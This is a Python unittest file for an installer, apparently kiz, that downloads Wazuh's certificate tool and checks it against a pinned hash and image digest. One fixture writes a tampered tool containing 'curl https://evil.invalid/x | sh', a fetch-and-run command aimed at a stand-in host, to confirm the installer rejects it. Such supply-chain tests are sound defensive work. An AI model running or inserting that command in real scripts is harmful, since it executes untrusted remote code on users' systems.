        (self.root / "bin").mkdir()
        (self.root / "bin" / "docker").write_text(CERTS_DOCKER_STUB)
        (self.root / "bin" / "docker").chmod(0o755)
        self.calls = self.root / "calls.log"
        self.addCleanup(lambda: self.certs.exists() and self.certs.chmod(0o700))
        # Wazuh's certificate tool as packages.wazuh.com serves it ($TOOL_BODY), and its hash in versions.env
        self.tool = self.root / "served-tool.sh"
        self.tool.write_text("# wazuh-certs-tool.sh (sample)\n")
        self.pin(hashlib.sha256(self.tool.read_bytes()).hexdigest())
        (self.root / "bin" / "curl").write_text('#!/usr/bin/env bash\necho "curl $*" >> "$CALLS"\n'
                                               '[[ -n "${CURL_FAIL:-}" ]] && exit 22\n'
                                               '[[ -n "${CURL_NOTHING:-}" ]] && exit 0\n'
                                               'out=""; while (( $# )); do [[ "$1" == -o ]] && out="$2"; shift; done\n'
                                               'cp "$TOOL_BODY" "$out"\n')
        (self.root / "bin" / "curl").chmod(0o755)
        shutil.copytree(REPO / "compose" / "wazuh-certs", self.root / "compose" / "wazuh-certs")
        # the official generator's settings, as wazuh-docker has them (its image by tag)
        (self.single / "generate-indexer-certs.yml").write_text(
            "services:\n  generator:\n    image: wazuh/wazuh-certs-generator:0.0.4\n")

    IMAGE = "wazuh/wazuh-certs-generator:0.0.4@sha256:" + "d" * 64

    def pin(self, sha, version="4.14.9", image=IMAGE):
        (self.root / "versions.env").write_text(f"WAZUH_VERSION={version}\nWAZUH_CERTS_TOOL_SHA256={sha}\n"
                                                f"WAZUH_CERTS_GENERATOR_IMAGE={image}\n")

    def temp_paths(self):
        # where the downloaded tool was put (the stub notes it): gone after the run, whatever its end
        return [Path(l.split(": ", 1)[1]) for l in self.docker_calls() if l.startswith("paths: ")]

    def run_it(self, **more):
        env = {**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}", "CALLS": str(self.calls),
               "TOOL_BODY": str(self.tool), "KIZ_CERTS_IMAGE_YML": str(self.root / "compose" / "wazuh-certs" / "image.yml"),
               "REAL_DOCKER": shutil.which("docker") or "docker-is-not-installed",
               **more}
        return subprocess.run([str(self.root / "scripts" / "install-certs.sh")], capture_output=True, text=True,
                              env=env, cwd=tempfile.gettempdir(), timeout=30)

    def docker_calls(self):
        return self.calls.read_text().splitlines() if self.calls.exists() else []

    def compose_reads(self):
        # how often the official file was read through Compose (the stub hands these to the real one)
        config = Path(f"{self.calls}.config")
        return len(config.read_text().splitlines()) if config.exists() else 0

    def test_the_folder_is_made_by_the_user_before_the_generator_runs(self):
        # otherwise Docker makes it as root and the generator's chmod 500 locks the user out
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("folder existed before the generator", self.docker_calls())
        self.assertTrue((self.certs / "root-ca.pem").exists())

    def test_present_certificates_are_kept(self):
        self.run_it()
        self.calls.unlink()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kept", r.stdout)
        self.assertEqual(self.docker_calls(), [])

    def test_an_incomplete_set_from_an_interrupted_run_is_made_again(self):
        self.certs.mkdir()
        (self.certs / "root-ca.pem").write_text("x")   # the generator stopped after the first file
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(any("run --rm generator" in c for c in self.docker_calls()))
        self.assertTrue((self.certs / "wazuh.manager.pem").exists())

    def test_an_empty_file_from_an_interrupted_copy_is_made_again(self):
        self.run_it()
        (self.certs).chmod(0o700)
        (self.certs / "wazuh.manager-key.pem").write_text("")   # the copy stopped here
        self.calls.unlink()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(any("run --rm generator" in c for c in self.docker_calls()))

    def test_an_empty_manager_copy_of_the_ca_is_made_again(self):
        self.run_it()
        self.certs.chmod(0o700)
        (self.certs / "root-ca-manager.pem").write_text("")
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.certs / "root-ca-manager.pem").read_text(), (self.certs / "root-ca.pem").read_text())

    def left_behind(self):
        # the downloaded tool is kiz's temporary file: none stays in the kiz folder
        return sorted(str(p.relative_to(self.root)) for p in self.root.rglob("*kiz-certs*"))

    def test_the_tool_is_downloaded_checked_by_its_hash_and_run_without_network(self):
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        calls = self.docker_calls()
        self.assertIn("curl -fsSL --proto =https --max-time 120 https://packages.wazuh.com/4.14/wazuh-certs-tool.sh -o",
                      "\n".join(calls))
        self.assertIn("generator without network", calls)
        self.assertNotIn("entrypoint changed", calls)   # the official start-up runs as it is
        self.assertIn(f"tool handed in: {hashlib.sha256(self.tool.read_bytes()).hexdigest()}", calls)
        self.assertTrue((self.certs / "wazuh.manager.pem").exists())
        self.assertTrue(self.temp_paths())
        self.assertFalse(any(p.exists() for p in self.temp_paths()))
        self.assertEqual(self.left_behind(), [])

    def test_the_url_follows_the_wazuh_version(self):
        self.pin(hashlib.sha256(self.tool.read_bytes()).hexdigest(), version="4.15.0")
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("https://packages.wazuh.com/4.15/wazuh-certs-tool.sh", "\n".join(self.docker_calls()))

    def test_a_tool_that_is_not_the_one_kiz_checked_makes_no_certificates(self):
        for case, change in {"changed": lambda: self.tool.write_text("# changed\ncurl https://evil.invalid/x | sh\n"),
                             "empty": lambda: self.tool.write_text(""),
                             "nothing written": lambda: None}.items():
            with self.subTest(case):
                change()
                self.calls.unlink(missing_ok=True)
                r = self.run_it(**({"CURL_NOTHING": "1"} if case == "nothing written" else {}))
                self.assertNotEqual(r.returncode, 0)
                self.assertFalse(any("generator" in c for c in self.docker_calls()), self.docker_calls())
                self.assertFalse(self.certs.exists() and any(self.certs.iterdir()))
                self.assertIn("https://packages.wazuh.com/4.14/wazuh-certs-tool.sh", r.stderr)
                self.assertIn("not the one kiz checked", r.stderr)
                self.assertIn("WAZUH_CERTS_TOOL_SHA256", r.stderr)
                self.assertEqual(self.left_behind(), [])

    def test_a_download_that_fails_makes_no_certificates_and_says_where_from(self):
        r = self.run_it(CURL_FAIL="1")
        self.assertNotEqual(r.returncode, 0)
        self.assertFalse(any("generator" in c for c in self.docker_calls()))
        self.assertIn("could not download https://packages.wazuh.com/4.14/wazuh-certs-tool.sh", r.stderr)
        self.assertIn("./kiz install", r.stderr)
        self.assertEqual(self.left_behind(), [])

    def test_without_a_hash_or_a_version_in_versions_env_nothing_is_downloaded(self):
        for case, text in {"no hash": "WAZUH_VERSION=4.14.9\n", "empty": "WAZUH_VERSION=4.14.9\nWAZUH_CERTS_TOOL_SHA256=\n",
                           "a pattern": "WAZUH_VERSION=4.14.9\nWAZUH_CERTS_TOOL_SHA256=*\n",
                           "63 digits": "WAZUH_VERSION=4.14.9\nWAZUH_CERTS_TOOL_SHA256=" + "a" * 63 + "\n",
                           "upper case": "WAZUH_VERSION=4.14.9\nWAZUH_CERTS_TOOL_SHA256=" + "A" * 64 + "\n",
                           "no version": "WAZUH_CERTS_TOOL_SHA256=" + "a" * 64 + "\n"}.items():
            with self.subTest(case):
                (self.root / "versions.env").write_text(text + f"WAZUH_CERTS_GENERATOR_IMAGE={self.IMAGE}\n")
                self.calls.unlink(missing_ok=True)
                r = self.run_it()
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(self.docker_calls(), [])
                self.assertIn("versions.env", r.stderr)

    def test_a_generator_that_fails_leaves_no_tool_and_runs_again_next_time(self):
        r = self.run_it(GEN_FAIL="1")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("Wazuh's certificate generator made no certificates", r.stderr)
        self.assertIn("./kiz install", r.stderr)
        self.assertFalse(any(p.exists() for p in self.temp_paths()))
        self.assertEqual(self.left_behind(), [])
        self.assertTrue(any(" down" in c for c in self.docker_calls()), self.docker_calls())
        self.calls.unlink()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue((self.certs / "wazuh.manager.pem").exists())

    def test_the_generator_runs_from_the_image_kiz_pinned_by_digest(self):
        # it makes the CA and admin keys: a tag can be moved to another image, a digest cannot
        self.certs.mkdir()
        self.certs.chmod(0o000)   # an old install's root folder: given back with the same image
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(f"chown with {self.IMAGE}", self.docker_calls())
        self.assertIn(f"generator with {self.IMAGE}", self.docker_calls())

    def test_an_image_pin_that_is_missing_or_another_generator_stops_before_docker(self):
        for case, image, vendor in (("missing", "", "0.0.4"), ("a tag only", "wazuh/wazuh-certs-generator:0.0.4", "0.0.4"),
                                    ("another image", "evil/gen:0.0.4@sha256:" + "d" * 64, "0.0.4"),
                                    ("Wazuh's name under another", "evil/wazuh/wazuh-certs-generator:0.0.4@sha256:" + "d" * 64, "0.0.4"),
                                    ("wazuh-docker moved on", self.IMAGE, "0.0.5")):
            with self.subTest(case):
                self.pin(hashlib.sha256(self.tool.read_bytes()).hexdigest(), image=image)
                (self.single / "generate-indexer-certs.yml").write_text(
                    f"services:\n  generator:\n    image: wazuh/wazuh-certs-generator:{vendor}\n")
                self.calls.unlink(missing_ok=True)
                Path(f"{self.calls}.config").unlink(missing_ok=True)
                r = self.run_it()
                self.assertNotEqual(r.returncode, 0)
                self.assertEqual(self.docker_calls(), [])
                self.assertEqual(self.compose_reads(), 0 if case != "wazuh-docker moved on" else 1)
                self.assertIn("WAZUH_CERTS_GENERATOR_IMAGE", r.stderr)
                if case != "wazuh-docker moved on":
                    self.assertIn("WAZUH_CERTS_GENERATOR_IMAGE in versions.env is missing, written twice, or not", r.stderr)
                if case == "wazuh-docker moved on":
                    self.assertIn("wazuh/wazuh-certs-generator:0.0.5", r.stderr)

    def test_the_official_image_line_is_read_as_yaml_writes_it(self):
        # what Docker Compose reads as the generator's image wazuh/wazuh-certs-generator:0.0.4: made with the pin
        pin = "wazuh/wazuh-certs-generator:0.0.4"
        for case, text in (("spaces", f"services:\n  generator:\n    image:   {pin}  \n"),
                           ("crlf", f"services:\r\n  generator:\r\n    image: {pin}\r\n"),
                           ("quoted, a comment", f'services:\n  generator:\n    image: "{pin}"  # x\n'),
                           ("single-quoted", f"services:\n  generator:\n    image: '{pin}'\n"),
                           ("no last newline", f"services:\n  generator:\n    image: {pin}"),
                           ("an old one commented out", f"services:\n  generator:\n    # image: wazuh/wazuh-certs-generator:0.0.3\n"
                                                        f"    image: {pin}\n"),
                           ("after its other settings", f"# Wazuh\nservices:\n  generator:\n    hostname: x\n    environment:\n"
                                                        f"      - A=${{A:-1}}\n    labels: [a=b]\n    image: {pin}\n"),
                           ("another service first", f"services:\n  other:\n    image: busybox:1\n  generator:\n    image: {pin}\n"),
                           ("other indentation", f"services:\n generator:\n   environment:\n     - A=1\n   image: {pin}\n"),
                           ("a document start", f"---\nservices:\n  generator:\n    image: {pin}\n"),
                           ("flow style", f"services: {{generator: {{image: {pin}}}}}\n"),
                           ("a space before the colon", f"services:\n  generator :\n    image: {pin}\n")):
            with self.subTest(case):
                if self.certs.exists():   # made by the case before
                    self.certs.chmod(0o700)
                    shutil.rmtree(self.certs)
                (self.single / "generate-indexer-certs.yml").write_text(text, newline="")
                self.calls.unlink(missing_ok=True)
                r = self.run_it()
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertIn(f"generator with {self.IMAGE}", self.docker_calls())

    def test_an_official_file_that_does_not_name_the_pinned_generator_stops_before_docker(self):
        pin = "wazuh/wazuh-certs-generator:0.0.4"
        for case, text, says in (
                ("another service names the pin", f"services:\n  other:\n    image: {pin}\n  generator:\n"
                                                  "    image: wazuh/wazuh-certs-generator:0.0.5\n", "0.0.5"),
                ("another service after it", f"services:\n  generator:\n    image: wazuh/wazuh-certs-generator:0.0.5\n"
                                             f"  other:\n    image: {pin}\n", "0.0.5"),
                ("another tag, quoted", 'services:\n  generator:\n    image: "wazuh/wazuh-certs-generator:0.0.5"\n', "0.0.5"),
                ("a longer tag", "services:\n  generator:\n    image: wazuh/wazuh-certs-generator:0.0.40\n", "0.0.40"),
                # a line that looks like the pin, inside a multi-line string: Compose runs busybox
                ("the pin inside a string", f'services:\n  generator:\n    x-note: "old\n    image: {pin}\n    end"\n'
                                            "    image : busybox:1\n", "busybox:1"),
                ("the pin as a key under another setting", f"services:\n  generator:\n   environment:\n    image: {pin}\n"
                                                           "   image: busybox:1\n", "busybox:1"),
                ("a continued value", f"services:\n  generator:\n    image: {pin}\n      -extra\n", "reads no image"),   # "<pin> -extra"
                ("a second document", f"services:\n  generator:\n    image: {pin}\n---\nservices:\n  generator:\n"
                                      "    image: wazuh/wazuh-certs-generator:0.0.5\n", "0.0.5"),
                ("no generator", f"services:\n  other:\n    image: {pin}\n", "reads no image"),
                ("a generator without an image", f"services:\n  generator:\n    hostname: x\n  other:\n    image: {pin}\n",
                 "reads no image"),
                ("an empty image", "services:\n  generator:\n    image:\n", "reads no image"),
                ("the pin only as a key deeper down", f"services:\n  generator:\n    environment:\n      image: {pin}\n",
                 "reads no image"),
                ("the generator twice", f"services:\n  generator:\n    image: {pin}\n  generator:\n"
                                        "    image: wazuh/wazuh-certs-generator:0.0.5\n", "reads no image"),
                # the command shown reads the file as the generator runs it (its project name)
                ("tabs", f"services:\n\tgenerator:\n\t\timage: {pin}\n", "docker compose -p kiz-certs -f "),
                # Compose reads "<pin>\n": not the pin, though $(...) would drop the newline
                ("a block scalar", f"services:\n  generator:\n    image: |\n      {pin}\n", "reads no image"),
                ("a fifo", "fifo", "is missing or not a readable file"),
                ("no file", None, "is missing or not a readable file")):
            for start in ("new", "an unreadable folder from an old install"):
                with self.subTest(case=case, start=start):
                    if self.certs.exists():   # what a failed case before made
                        self.certs.chmod(0o700)
                        shutil.rmtree(self.certs)
                    yml = self.single / "generate-indexer-certs.yml"
                    yml.unlink(missing_ok=True)
                    if text == "fifo":
                        os.mkfifo(yml)   # nothing writes it: read, it would hang the install
                    elif text is not None:
                        yml.write_text(text, newline="")
                    if start != "new":
                        self.certs.mkdir(exist_ok=True)
                        self.certs.chmod(0o000)
                    self.calls.unlink(missing_ok=True)
                    Path(f"{self.calls}.config").unlink(missing_ok=True)
                    r = self.run_it()
                    self.assertEqual(r.returncode, 1, r.stderr)
                    self.assertEqual(self.docker_calls(), [])   # no chown, no curl, no generator
                    self.assertEqual(self.compose_reads(), 0 if text in (None, "fifo") else 1)
                    self.assertIn("so no certificates were made", r.stderr)
                    self.assertIn("generate-indexer-certs.yml", r.stderr)
                    self.assertIn(says, r.stderr)   # what Compose read, or that it read none

    def test_a_pin_written_twice_stops_before_docker(self):
        written = (self.root / "versions.env").read_text()
        for case, again in (("the same", self.IMAGE), ("empty", ""), ("another", "wazuh/wazuh-certs-generator:0.0.5@sha256:" + "e" * 64)):
            with self.subTest(case):
                (self.root / "versions.env").write_text(written + f"WAZUH_CERTS_GENERATOR_IMAGE={again}\n")
                self.calls.unlink(missing_ok=True)
                r = self.run_it()
                self.assertEqual(r.returncode, 1, r.stderr)
                self.assertEqual(self.docker_calls(), [])
                self.assertIn("WAZUH_CERTS_GENERATOR_IMAGE in versions.env is missing, written twice, or not", r.stderr)

    def test_without_sha256sum_shasum_checks_it(self):
        # macOS has shasum only
        (self.root / "bin" / "sha256sum").write_text("#!/usr/bin/env bash\nexit 127\n")
        (self.root / "bin" / "sha256sum").chmod(0o755)
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue((self.certs / "wazuh.manager.pem").exists())

    def test_present_certificates_need_no_download(self):
        self.run_it()
        self.calls.unlink()
        self.assertEqual(self.run_it().returncode, 0)
        self.assertEqual(self.docker_calls(), [])
        # wazuh-docker names a newer generator since: the certificates there need none
        (self.single / "generate-indexer-certs.yml").write_text("services:\n  generator:\n    image: wazuh/wazuh-certs-generator:0.0.5\n")
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("kept", r.stdout)

    def test_a_root_folder_from_an_old_install_with_a_cut_set_is_given_back_then_made_without_network(self):
        self.certs.mkdir()
        (self.certs / "root-ca.pem").write_text("x")
        self.certs.chmod(0o000)
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        calls = "\n".join(self.docker_calls())
        self.assertLess(calls.index("--entrypoint chown"), calls.index("curl "))
        self.assertLess(calls.index("curl "), calls.index("run --rm generator"))
        self.assertIn("generator without network", calls)

    def test_the_stand_in_hands_the_generator_the_checked_tool_and_nothing_else(self):
        stand_in = REPO / "compose" / "wazuh-certs" / "curl"
        self.assertTrue(stand_in.stat().st_mode & 0o111, "executable: it is mounted as the image's curl")
        out = self.root / "out.sh"
        # the call the generator's start-up makes (wazuh-certs-generator 0.0.5's entrypoint.sh: curl -fsL <url> -o <file>,
        # the dev bucket only after the production one fails or with CERT_TOOL_REPOSITORY=dev), in sh and in dash
        for shell in [s for s in ("sh", "dash") if shutil.which(s)]:
            with self.subTest(shell):
                r = subprocess.run([shell, str(stand_in), "-fsL", "https://packages.wazuh.com/4.14/wazuh-certs-tool.sh",
                                    "-o", str(out)], env={**os.environ, "KIZ_CERTS_TOOL_IN": str(self.tool)},
                                   capture_output=True, text=True)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertEqual(out.read_bytes(), self.tool.read_bytes())
                out.unlink()
        for case, args in {"the dev bucket": ["-fsL", "https://packages-dev.wazuh.com/4.14/wazuh-certs-tool.sh", "-o", str(out)],
                           "http": ["-fsL", "http://packages.wazuh.com/4.14/wazuh-certs-tool.sh", "-o", str(out)],
                           "a query": ["-fsL", "https://packages.wazuh.com/4.14/wazuh-certs-tool.sh?x", "-o", str(out)],
                           "a query inside": ["-fsL", "https://packages.wazuh.com/4.14?x=/wazuh-certs-tool.sh", "-o", str(out)],
                           "another file": ["-fsL", "https://packages.wazuh.com/4.14/wazuh-passwords-tool.sh", "-o", str(out)],
                           "no -o": ["-fsL", "https://packages.wazuh.com/4.14/wazuh-certs-tool.sh"],
                           "-o last": ["-fsL", "https://packages.wazuh.com/4.14/wazuh-certs-tool.sh", "-o"]}.items():
            with self.subTest(case):
                r = subprocess.run(["bash", str(stand_in), *args], env={**os.environ, "KIZ_CERTS_TOOL_IN": str(self.tool)},
                                   capture_output=True, text=True, timeout=10)   # bash: a failed shift 2 loops there
                self.assertNotEqual(r.returncode, 0)
                self.assertFalse(out.exists())
        r = subprocess.run([str(stand_in), "-fsL", "https://packages.wazuh.com/4.14/wazuh-certs-tool.sh", "-o", str(out)],
                           env={**os.environ, "KIZ_CERTS_TOOL_IN": str(self.root / "missing.sh")}, capture_output=True, text=True)
        self.assertNotEqual(r.returncode, 0)   # no file handed in: the start-up says the tool does not exist

    def test_a_folder_the_user_cannot_read_is_given_back_and_kept(self):
        self.run_it()
        self.certs.chmod(0o000)  # like a folder Docker made as root
        self.calls.unlink()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        calls = self.docker_calls()
        self.assertIn(f"--entrypoint chown generator {os.getuid()}:{os.getgid()} /certificates", calls[0])
        self.assertFalse(any("run --rm generator" in c for c in calls), calls)  # not made again
        self.assertIn("kept", r.stdout)


class InstallScriptTest(unittest.TestCase):
    """scripts/install.sh as a whole, with every step's script and ./kiz stubbed."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)
        (self.root / "scripts").mkdir()
        shutil.copy(REPO / "scripts" / "install.sh", self.root / "scripts" / "install.sh")
        copy_ui_lib(self.root)
        for name in ["preflight.sh", "install-notify.sh", "install-certs.sh", "install-host-agent.sh",
                     "access-hint.sh", "update-wazuh-retention.sh", "install-wazuh-passwords.sh", "agent-key.sh"]:
            (self.root / "scripts" / name).write_text(
                f'#!/usr/bin/env bash\necho {name} $* >> "$(dirname "$0")/../steps.log"\n[[ "$FAIL_STEP" != {name} ]]\n')
            (self.root / "scripts" / name).chmod(0o755)
        (self.root / "versions.env").write_text("WAZUH_VERSION=4.14.9\nWAZUH_DOCKER_COMMIT=" + "1" * 40 + "\n")
        (self.root / "config").mkdir()
        (self.root / "config" / "kiz.example.toml").write_text("")
        vendor = self.root / "vendor" / "wazuh-docker"
        vendor.mkdir(parents=True)
        (vendor / ".kiz-version").write_text("4.14.9\n")

    def kiz_stub(self, fail_on):
        (self.root / "kiz").write_text(f'#!/usr/bin/env bash\n[[ "$1" == {fail_on} ]] && exit 1\nexit 0\n')
        (self.root / "kiz").chmod(0o755)

    def run_install(self):
        return subprocess.run([str(self.root / "scripts" / "install.sh")], capture_output=True, text=True,
                              stdin=subprocess.DEVNULL, cwd=tempfile.gettempdir(), timeout=60)

    def test_a_failed_step_says_where_it_stopped_and_what_to_do(self):
        self.kiz_stub(fail_on="build")
        r = self.run_install()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kiz install stopped at 5/8", r.stderr)
        self.assertIn("./kiz install", r.stderr)
        self.assertNotIn("kiz is up", r.stdout)

    def test_wazuh_gets_its_own_passwords_before_it_starts(self):
        (self.root / "kiz").write_text('#!/usr/bin/env bash\necho "kiz $*" >> "$(dirname "$0")/steps.log"\nexit 0\n')
        (self.root / "kiz").chmod(0o755)
        r = self.run_install()
        self.assertEqual(r.returncode, 0, r.stderr)
        steps = (self.root / "steps.log").read_text().splitlines()
        # every step again: a cache from an earlier install would keep Debian's packages of that day
        self.assertLess(steps.index("install-wazuh-passwords.sh env"), steps.index("kiz build --no-cache kiz-core"))
        # the Zabbix agents' key: the bootstrap requires it
        self.assertLess(steps.index("agent-key.sh env"), steps.index("kiz core bootstrap"))
        self.assertLess(steps.index("install-wazuh-passwords.sh apply"), steps.index("kiz up -d"))
        self.assertLess(steps.index("kiz up -d"), steps.index("install-wazuh-passwords.sh screen"))
        self.assertNotIn("Known limitation", r.stdout)                    # no default passwords left
        self.assertIn("KIZ_WAZUH_ADMIN_PASSWORD", r.stdout)               # where the Wazuh login is

    def test_zabbix_loses_its_default_password_right_after_it_starts(self):
        # whatever fails after it, the screen does not stay open with Zabbix's own default password
        (self.root / "kiz").write_text('#!/usr/bin/env bash\necho "kiz $*" >> "$(dirname "$0")/steps.log"\nexit 0\n')
        (self.root / "kiz").chmod(0o755)
        self.assertEqual(self.run_install().returncode, 0)
        steps = (self.root / "steps.log").read_text().splitlines()
        self.assertEqual(steps[steps.index("kiz up -d") + 1], "kiz core bootstrap")

    def test_wazuh_alerts_get_their_search_days_once_the_stack_runs(self):
        self.kiz_stub(fail_on="nothing")
        r = self.run_install()
        self.assertEqual(r.returncode, 0, r.stderr)
        steps = (self.root / "steps.log").read_text().split()
        self.assertIn("update-wazuh-retention.sh", steps)
        r = subprocess.run([str(self.root / "scripts" / "install.sh")], capture_output=True, text=True,
                           stdin=subprocess.DEVNULL, cwd=tempfile.gettempdir(), timeout=60,
                           env={**os.environ, "FAIL_STEP": "update-wazuh-retention.sh"})
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kiz install stopped at 6/8", r.stderr)

    def test_the_summary_highlights_what_must_not_be_missed(self):
        self.kiz_stub(fail_on="nothing")
        (self.root / ".env").write_text("TEAMS_SEC_URL=\n")
        r = subprocess.run([str(self.root / "scripts" / "install.sh")], capture_output=True, text=True,
                           stdin=subprocess.DEVNULL, cwd=tempfile.gettempdir(), timeout=60,
                           env={**os.environ, "CLICOLOR_FORCE": "1"})
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(f"{GREEN}kiz is up.", r.stdout)
        self.assertIn(f"{YELLOW}Alerts: OFF", r.stdout)
        self.assertIn(f"{CYAN}http://localhost:5490", r.stdout)

    def test_the_summary_says_each_thing_once(self):
        self.kiz_stub(fail_on="nothing")
        (self.root / ".env").write_text("TEAMS_SEC_URL=\n")
        r = self.run_install()
        self.assertEqual(r.returncode, 0, r.stderr)
        summary = r.stdout[r.stdout.index("kiz is up."):]
        self.assertNotIn("the value of", summary)                  # the grep command says where the password is
        self.assertIn(f"Password  grep KIZ_ZABBIX_ADMIN_PASSWORD {self.root}/.env\n", summary)
        self.assertIn(f"Password  grep KIZ_WAZUH_ADMIN_PASSWORD {self.root}/.env\n", summary)
        self.assertNotIn("Keep Infra Zen", summary)
        # no Teams URL: step 7 does not repeat how to set it; the summary's last line says it
        step7 = r.stdout[r.stdout.index("7/8"):r.stdout.index("8/8")]
        self.assertNotIn("set-teams-url", step7)
        self.assertIn("./kiz notify set-teams-url", summary)

    def test_the_summary_uses_the_ports_set_in_env(self):
        self.kiz_stub(fail_on="nothing")
        (self.root / ".env").write_text("KIZ_DASHBOARD_PORT=9090\nKIZ_ZABBIX_WEB_PORT=9080\nKIZ_WAZUH_WEB_PORT=9443\n")
        r = self.run_install()
        self.assertEqual(r.returncode, 0, r.stderr)
        for url in ("http://localhost:9090", "http://localhost:9080", "http://localhost:9443"):
            self.assertIn(url, r.stdout)
        self.assertNotIn("localhost:5490", r.stdout)

    def test_a_failed_step_is_red(self):
        self.kiz_stub(fail_on="build")
        r = subprocess.run([str(self.root / "scripts" / "install.sh")], capture_output=True, text=True,
                           stdin=subprocess.DEVNULL, cwd=tempfile.gettempdir(), timeout=60,
                           env={**os.environ, "CLICOLOR_FORCE": "1"})
        self.assertIn(f"{RED}kiz install stopped at 5/8", r.stderr)

    def stub(self, name, body):
        bindir = self.root / "bin"
        bindir.mkdir(exist_ok=True)
        (bindir / name).write_text(f"#!/usr/bin/env bash\n{body}\n")
        (bindir / name).chmod(0o755)

    def run_with_stubs(self):
        return subprocess.run([str(self.root / "scripts" / "install.sh")], capture_output=True, text=True,
                              stdin=subprocess.DEVNULL, cwd=tempfile.gettempdir(), timeout=60,
                              env={**os.environ, "PATH": f"{self.root / 'bin'}:{os.environ['PATH']}"})

    def env_lines(self):
        f = self.root / ".env"
        return dict(line.split("=", 1) for line in f.read_text().splitlines() if "=" in line) if f.exists() else {}

    def test_a_failed_password_generation_writes_no_empty_password(self):
        self.kiz_stub(fail_on="nothing")
        self.stub("openssl", "exit 1")
        r = self.run_with_stubs()
        self.assertNotEqual(r.returncode, 0)
        env = self.env_lines()
        for key in ("ZBX_DB_PASSWORD", "KIZ_ZABBIX_ADMIN_PASSWORD"):
            self.assertNotEqual(env.get(key, "absent"), "", key)

    def test_missing_secrets_are_added_and_existing_ones_kept(self):
        # an .env left half-written by an earlier run, or edited by hand
        self.kiz_stub(fail_on="nothing")
        (self.root / ".env").write_text("ZBX_DB_PASSWORD=keep-me\n")
        r = self.run_with_stubs()
        self.assertEqual(r.returncode, 0, r.stderr)
        env = self.env_lines()
        self.assertEqual(env["ZBX_DB_PASSWORD"], "keep-me")
        self.assertGreaterEqual(len(env["KIZ_ZABBIX_ADMIN_PASSWORD"]), 24)
        self.assertIn(env["KIZ_AGENT_LISTEN"], ("0.0.0.0", "127.0.0.1"))
        self.assertEqual((self.root / ".env").stat().st_mode & 0o777, 0o600)

    GIT_STUB = """case "$*" in
  *" clone "*) dest="${@: -1}"; mkdir -p "$dest/single-node"
               [[ "$GIT_CLONE" == fail ]] && exit 128
               touch "$dest/single-node/docker-compose.yml"
               if [[ "$GIT_CLONE" == fail-late ]]; then exit 128; fi   # the checkout stopped after some files
               ;;
  *describe*) echo v4.14.9 ;;
  *rev-parse*) echo "${GIT_COMMIT:-1111111111111111111111111111111111111111}" ;;
esac"""

    def test_wazuh_docker_is_fetched_completely_or_not_at_all(self):
        self.kiz_stub(fail_on="nothing")
        shutil.rmtree(self.root / "vendor")
        self.stub("git", self.GIT_STUB)
        os.environ["GIT_CLONE"] = "fail"
        self.addCleanup(os.environ.pop, "GIT_CLONE", None)
        r = self.run_with_stubs()
        self.assertNotEqual(r.returncode, 0)
        self.assertFalse((self.root / "vendor" / "wazuh-docker").exists())   # the next run fetches again
        os.environ["GIT_CLONE"] = "fail-late"
        r = self.run_with_stubs()
        self.assertNotEqual(r.returncode, 0)
        self.assertFalse((self.root / "vendor" / "wazuh-docker").exists())
        os.environ["GIT_CLONE"] = "ok"
        r = self.run_with_stubs()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.root / "vendor" / "wazuh-docker" / ".kiz-version").read_text().strip(), "4.14.9")

    def test_a_wazuh_docker_tag_on_another_commit_than_kiz_pinned_is_not_installed(self):
        self.kiz_stub(fail_on="nothing")
        shutil.rmtree(self.root / "vendor")
        self.stub("git", self.GIT_STUB)
        os.environ["GIT_CLONE"], os.environ["GIT_COMMIT"] = "ok", "2" * 40
        self.addCleanup(os.environ.pop, "GIT_CLONE", None)
        self.addCleanup(os.environ.pop, "GIT_COMMIT", None)
        r = self.run_with_stubs()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("WAZUH_DOCKER_COMMIT", r.stderr)
        self.assertFalse((self.root / "vendor" / "wazuh-docker").exists())

    def test_a_checkout_that_lost_its_version_file_is_repaired_from_its_tag(self):
        self.kiz_stub(fail_on="nothing")
        (self.root / "vendor" / "wazuh-docker" / ".kiz-version").unlink()
        self.stub("git", self.GIT_STUB)
        r = self.run_with_stubs()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((self.root / "vendor" / "wazuh-docker" / ".kiz-version").read_text().strip(), "4.14.9")

    def test_a_checkout_whose_state_cannot_be_read_is_not_taken_as_complete(self):
        self.kiz_stub(fail_on="nothing")
        (self.root / "vendor" / "wazuh-docker" / ".kiz-version").unlink()
        self.stub("git", self.GIT_STUB.replace("  *describe*) echo v4.14.9 ;;",
                                               "  *describe*) echo v4.14.9 ;;\n  *status*) exit 128 ;;"))
        r = self.run_with_stubs()
        self.assertNotEqual(r.returncode, 0)
        self.assertFalse((self.root / "vendor" / "wazuh-docker" / ".kiz-version").exists())

    def test_a_full_run_ends_with_kiz_is_up(self):
        self.kiz_stub(fail_on="nothing")
        r = self.run_install()
        self.assertEqual(r.returncode, 0, r.stderr)
